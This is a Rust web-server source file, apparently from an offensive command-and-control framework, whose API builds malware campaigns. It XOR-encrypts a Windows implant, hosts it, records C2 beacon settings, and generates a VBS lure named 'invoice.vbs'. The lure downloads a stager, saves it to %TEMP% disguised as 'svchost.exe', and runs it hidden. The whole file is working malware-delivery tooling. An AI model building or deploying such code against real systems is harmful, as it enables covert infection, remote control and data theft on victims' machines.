use crate::state::AppState;
use axum::{
    extract::State,
    http::StatusCode,
    response::IntoResponse,
    routing::{get, post},
    Json, Router,
};
use serde::Deserialize;
use serde_json::json;
use std::sync::Arc;

pub fn routes(state: AppState) -> Router {
    Router::new()
        .route("/api/campaigns/build", post(build_campaign))
        .route("/api/campaigns/artifacts", get(list_artifacts))
        .with_state(state)
}

#[derive(Deserialize)]
pub struct BuildCampaignRequest {
    /// Raw string stage key (XOR). e.g. "Testing123!"
    stage_key: String,
    /// Where the stager will download stage-2 from (the hosted implant.enc URL).
    #[serde(default)]
    stage_url: String,
    /// C2 config the implant will use to beacon.
    c2_host: String,
    #[serde(default)]
    c2_port: u16,
    #[serde(default)]
    c2_channel: String,
    /// Optional Kasturi server URL — reported back for the client to deliver.
    #[serde(default)]
    kasturi_server: String,
}

/// Single-byte-cycling XOR, byte-identical to Badang's `xor_encrypt`.
fn xor_encrypt(data: &[u8], key: &[u8]) -> Vec<u8> {
    data.iter()
        .enumerate()
        .map(|(i, b)| b ^ key[i % key.len()])
        .collect()
}

async fn build_campaign(
    State(state): State<AppState>,
    Json(req): Json<BuildCampaignRequest>,
) -> impl IntoResponse {
    let payloads_dir = Arc::clone(&state.payloads_dir);
    let result = tokio::task::spawn_blocking(move || {
        run_build(&payloads_dir, &req)
    })
    .await;

    match result {
        Ok(Ok(resp)) => (StatusCode::OK, Json(resp)).into_response(),
        Ok(Err(e)) => (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(json!({ "error": e })),
        )
            .into_response(),
        Err(e) => (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(json!({ "error": format!("join error: {}", e) })),
        )
            .into_response(),
    }
}

fn run_build(
    payloads_dir: &std::path::Path,
    req: &BuildCampaignRequest,
) -> Result<serde_json::Value, String> {
    std::fs::create_dir_all(payloads_dir).map_err(|e| format!("mkdir payloads: {}", e))?;

    // Locate the pre-built implant. The heavy `cargo build` step is a
    // documented prerequisite (needs the Rust+mingw toolchain on the server).
    let implant = locate_implant()?;
    let implant_bytes = std::fs::read(&implant).map_err(|e| format!("read implant: {}", e))?;

    // XOR-encrypt the implant with the stage key.
    if req.stage_key.is_empty() {
        return Err("stage_key is required".to_string());
    }
    let enc = xor_encrypt(&implant_bytes, req.stage_key.as_bytes());

    // Host the encrypted blob.
    let ts = chrono::Utc::now().format("%Y%m%d_%H%M%S");
    let enc_name = format!("implant_{}.enc", ts);
    let enc_path = payloads_dir.join(&enc_name);
    std::fs::write(&enc_path, &enc)
        .map_err(|e| format!("write implant.enc: {}", e))?;

    // The stage URL defaults to the Jebat-hosted path if not provided.
    let stage_url = if req.stage_url.is_empty() {
        format!("/payloads/{}", enc_name)
    } else {
        req.stage_url.clone()
    };

    // Emit a delivery wrapper (VBS) that downloads the stager. If a stager
    // binary was pre-built, reference it; otherwise note the build step.
    let stager_name = "stager.exe";
    let stager_path = payloads_dir.join(stager_name);
    let stager_available = stager_path.exists();
    let wrapper_name = "invoice.vbs";
    let wrapper_path = payloads_dir.join(wrapper_name);
    if stager_available {
        let wrapper = format!(
            "Set objHTTP = CreateObject(\"MSXML2.ServerXMLHTTP.6.0\")\r\n\
             objHTTP.Open \"GET\", \"{stage_url}\", False\r\n\
             objHTTP.Send\r\n\
             Set objStream = CreateObject(\"ADODB.Stream\")\r\n\
             objStream.Type = 1\r\n\
             objStream.Open\r\n\
             objStream.Write objHTTP.responseBody\r\n\
             objStream.SaveToFile CreateObject(\"WScript.Shell\").ExpandEnvironmentStrings(\"%TEMP%\") & \"\\\\svchost.exe\", 2\r\n\
             objStream.Close\r\n\
             CreateObject(\"WScript.Shell\").Run CreateObject(\"WScript.Shell\").ExpandEnvironmentStrings(\"%TEMP%\") & \"\\\\svchost.exe\", 0, False\r\n"
        );
        std::fs::write(&wrapper_path, wrapper.as_bytes())
            .map_err(|e| format!("write wrapper: {}", e))?;
    }

    // Optionally deliver via Kasturi — done by the client (browser/CLI), which
    // talks to Kasturi's API directly. Here we just report the stager path.
    let kasturi = if !req.kasturi_server.is_empty() {
        json!({
            "server": req.kasturi_server,
            "stager_path": stager_path.to_string_lossy(),
            "hint": "upload the stager to Kasturi's /api/payloads/upload-raw, then generate a wrapper via /api/payloads/generate pointing at its download URL",
        })
    } else {
        serde_json::Value::Null
    };

    Ok(json!({
        "implant": implant.file_name().and_then(|s| s.to_str()).unwrap_or("implant.exe"),
        "implant_size": implant_bytes.len(),
        "encrypted": enc_name,
        "encrypted_size": enc.len(),
        "stage_url": stage_url,
        "stager_available": stager_available,
        "stager_path": stager_path.to_string_lossy(),
        "wrapper": if stager_available { wrapper_name } else { "" },
        "c2": { "host": req.c2_host, "port": req.c2_port, "channel": req.c2_channel },
        "kasturi": kasturi,
    }))
}

fn locate_implant() -> Result<std::path::PathBuf, String> {
    // Search order: Jebat payloads dir (already-placed implant), then the
    // Badang sibling repo's Windows release target.
    let candidates = [
        std::path::PathBuf::from("payloads/implant.exe"),
        std::path::PathBuf::from("../badang/target/x86_64-pc-windows-gnu/release/implant.exe"),
        std::path::PathBuf::from("../../badang/target/x86_64-pc-windows-gnu/release/implant.exe"),
    ];
    for c in &candidates {
        if c.exists() {
            return Ok(c.clone());
        }
    }
    Err("implant.exe not found — build it first: cd badang && cargo build --release --target x86_64-pc-windows-gnu --bin implant (and place it in the payloads dir or a sibling badang repo)".to_string())
}

async fn list_artifacts(State(state): State<AppState>) -> impl IntoResponse {
    let payloads_dir = Arc::clone(&state.payloads_dir);
    let result = tokio::task::spawn_blocking(move || {
        let mut out = Vec::new();
        if let Ok(entries) = std::fs::read_dir(payloads_dir.as_path()) {
            for e in entries.flatten() {
                if let Ok(meta) = e.metadata() {
                    if meta.is_file() {
                        out.push(json!({
                            "filename": e.file_name().to_string_lossy(),
                            "size": meta.len(),
                        }));
                    }
                }
            }
        }
        out
    })
    .await;

    match result {
        Ok(artifacts) => (StatusCode::OK, Json(json!({ "artifacts": artifacts }))).into_response(),
        Err(e) => (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(json!({ "error": format!("join error: {}", e) })),
        )
            .into_response(),
    }
}
